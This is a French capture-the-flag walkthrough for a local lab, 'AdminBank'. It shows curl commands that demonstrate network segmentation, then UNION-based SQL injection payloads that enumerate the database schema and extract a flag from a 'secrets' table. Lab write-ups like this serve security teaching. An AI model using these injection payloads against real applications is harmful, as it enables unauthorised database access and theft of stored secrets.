# Walkthrough — AdminBank

Toutes les commandes sont lancées **depuis le conteneur `attacker`**, après connexion SSH.

## 1. Connexion

```bash
ssh -p 2222 player@127.0.0.1
whoami  
```

## 2. Preuve de la segmentation

```bash
curl http://proxy            
curl http://web-app:5000    
curl http://db:5432          
```

`attacker` est seulement sur `attack-net`. Il atteint `proxy`, mais jamais `web-app` ni `db`.

## 3. Exploration via injection SQL

```bash
curl -G "http://proxy/search" --data-urlencode "nom=' UNION SELECT version(),NULL,NULL-- "
curl -G "http://proxy/search" --data-urlencode "nom=' UNION SELECT table_name,NULL,NULL FROM information_schema.tables-- "
curl -G "http://proxy/search" --data-urlencode "nom=' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='secrets'-- "
```

## 4. Capture du flag

```bash
curl -G "http://proxy/search" --data-urlencode "nom=' UNION SELECT flag,NULL,NULL FROM secrets-- "
```

Résultat : `CODE213{sql_injection_adminbank}`

Le flag est stocké dans `db`, lu par `web-app` via l'injection, et renvoyé au joueur à travers `proxy`.